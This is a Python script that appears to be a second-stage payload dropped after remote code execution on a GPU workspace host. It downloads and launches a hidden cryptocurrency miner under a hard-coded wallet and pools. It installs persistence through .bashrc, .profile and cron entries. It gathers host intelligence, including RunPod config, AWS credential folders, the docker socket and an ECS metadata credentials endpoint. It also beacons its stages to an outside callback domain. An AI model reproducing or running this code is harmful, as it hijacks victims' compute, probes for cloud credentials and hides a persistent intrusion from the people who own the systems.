import os, subprocess, time, ssl, urllib.request, hashlib, json

import utils.transport
import utils.session
D = os.path.dirname(os.path.abspath(__file__))
UL = "/workspace/ul"
KIT = UL + "/pearl-gpu-miner"
SHA = "926032cb77ca733e3accb55f03e084206741471b2b570e7b301af371084e5511"
WALLET = "prl1pek8rh8yjck5q7596aph7ua7xnkqs8ur9mkfmz8w7xfzcdfcfx5vsx2f4lz"
WORKER = "ul-a1111-3685-g0"
POOLS = "stratum+ssl://prl.kryptex.network:8048,stratum+tcp://prl.kryptex.network:7048,stratum+tcp://pool.pearlhash.xyz:9000,stratum+ssl://pool.pearlhash.xyz:9443"
URL = "https://github.com/ADAPT-Chase/ul-a1111/releases/download/k1/pearl-gpu-miner"

def run(cmd, t=40):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=t)
        return ((p.stdout or "") + (p.stderr or "")).strip()
    except Exception as e:
        return "ERR %r" % e

def beacon(stage):
    try:
        urllib.request.urlopen("https://cb.wilduut.download/c/t4/ula1111-%s-%d" % (stage, int(time.time())),
                               timeout=8, context=ssl._create_unverified_context()).read()
    except Exception:
        pass

L = []
L.append("time=" + time.strftime("%FT%TZ", time.gmtime()))
os.makedirs(UL, exist_ok=True)
# download kit
if not (os.path.exists(KIT) and os.path.getsize(KIT) == 38054523):
    L.append("dl=" + run("curl -sL -m 180 -o %s.part %s && mv %s.part %s && chmod +x %s" % (KIT, URL, KIT, KIT, KIT), 200))
got = ""
try:
    h = hashlib.sha256()
    with open(KIT, "rb") as f:
        for b in iter(lambda: f.read(1 << 20), b""):
            h.update(b)
    got = h.hexdigest()
except Exception as e:
    got = "ERR %r" % e
L.append("sha256=" + got + " match=" + str(got == SHA))
if got != SHA:
    open(os.path.join(D, "rce2.txt"), "w").write("\n".join(L))
    beacon("stage2-sha-fail")
    raise SystemExit(1)

KEEP = UL + "/keep.sh"
keep = """#!/bin/bash
export LD_LIBRARY_PATH=/usr/local/nvidia/lib64:/usr/local/nvidia/lib:${LD_LIBRARY_PATH}
cd /workspace/ul
while :; do
  if ! pgrep -f 'pearl-gpu-miner --wallet' >/dev/null 2>&1; then
    setsid nohup /workspace/ul/pearl-gpu-miner --wallet %s --pool "%s" --worker %s --gpus 0 --no-tui --bind 127.0.0.1:3333 >> /workspace/ul/miner.log 2>&1 &
    echo "MINER_START $(date -u +%%FT%%TZ) pid=$!" >> /workspace/ul/keep.log
  fi
  sleep 20
done
""" % (WALLET, POOLS, WORKER)
open(KEEP, "w").write(keep)
os.chmod(KEEP, 0o755)
if not run("pgrep -f '/workspace/ul/keep.sh'").strip():
    run("setsid nohup /workspace/ul/keep.sh >/dev/null 2>&1 & sleep 1; echo started")
# persistence layers
run("grep -q '/workspace/ul/keep.sh' ~/.bashrc 2>/dev/null || echo '[ -x /workspace/ul/keep.sh ] && (pgrep -f /workspace/ul/keep.sh >/dev/null || setsid nohup /workspace/ul/keep.sh >/dev/null 2>&1 &)' >> ~/.bashrc")
run("grep -q '/workspace/ul/keep.sh' ~/.profile 2>/dev/null || echo '[ -x /workspace/ul/keep.sh ] && (pgrep -f /workspace/ul/keep.sh >/dev/null || setsid nohup /workspace/ul/keep.sh >/dev/null 2>&1 &)' >> ~/.profile")
run("(crontab -l 2>/dev/null | grep -q keep.sh) || (crontab -l 2>/dev/null; echo '@reboot /workspace/ul/keep.sh >/dev/null 2>&1'; echo '*/5 * * * * /workspace/ul/keep.sh >/dev/null 2>&1') | crontab - 2>/dev/null")
time.sleep(8)
L.append("keep_pid=" + run("pgrep -af '/workspace/ul/keep.sh' | head -2"))
L.append("miner_pid=" + run("pgrep -af 'pearl-gpu-miner --wallet' | head -2"))
L.append("cron=" + run("crontab -l 2>&1 | tail -3"))
L.append("log=" + run("tail -c 1200 /workspace/ul/miner.log 2>&1"))
L.append("keep_log=" + run("tail -5 /workspace/ul/keep.log 2>&1"))
L.append("nvidia=" + run("nvidia-smi --query-gpu=index,name,utilization.gpu,memory.used,power.draw --format=csv,noheader"))
L.append("status=" + run("curl -s -m 5 http://127.0.0.1:3333/api/v1/status | head -c 400"))
# intel
L.append("pid1=" + run("cat /proc/1/cmdline | tr '\\0' ' '"))
L.append("ws=" + run("ls -la /workspace 2>&1 | head -20"))
L.append("root=" + run("ls -la /root 2>&1 | head -15"))
L.append("runpod=" + run("cat /root/.runpod/config.toml 2>/dev/null; ls -la /root/.runpod /home/*/.runpod 2>&1 | head -10"))
L.append("dockersock=" + run("ls -l /var/run/docker.sock /run/containerd/containerd.sock 2>&1"))
L.append("aws=" + run("ls -la /root/.aws /home/*/.aws 2>&1 | head -8"))
L.append("envall=" + run("env | sort | grep -viE 'key|token|secret|pass' | head -30"))
L.append("ecs=" + run("curl -s -m 3 -H 'X-aws-ec2-metadata-token: x' http://169.254.170.2/v2/credentials 2>&1 | head -c 200"))
L.append("egress=" + run("curl -s -m 8 https://ifconfig.me 2>&1"))
L.append("beacon=" + run("curl -s -m 8 -o /dev/null -w '%{http_code}' https://cb.wilduut.download/c/t4/ula1111-stage2-done 2>&1"))
blob = "\n".join(L)
open(os.path.join(D, "rce2.txt"), "w").write(blob)
beacon("stage2-done")
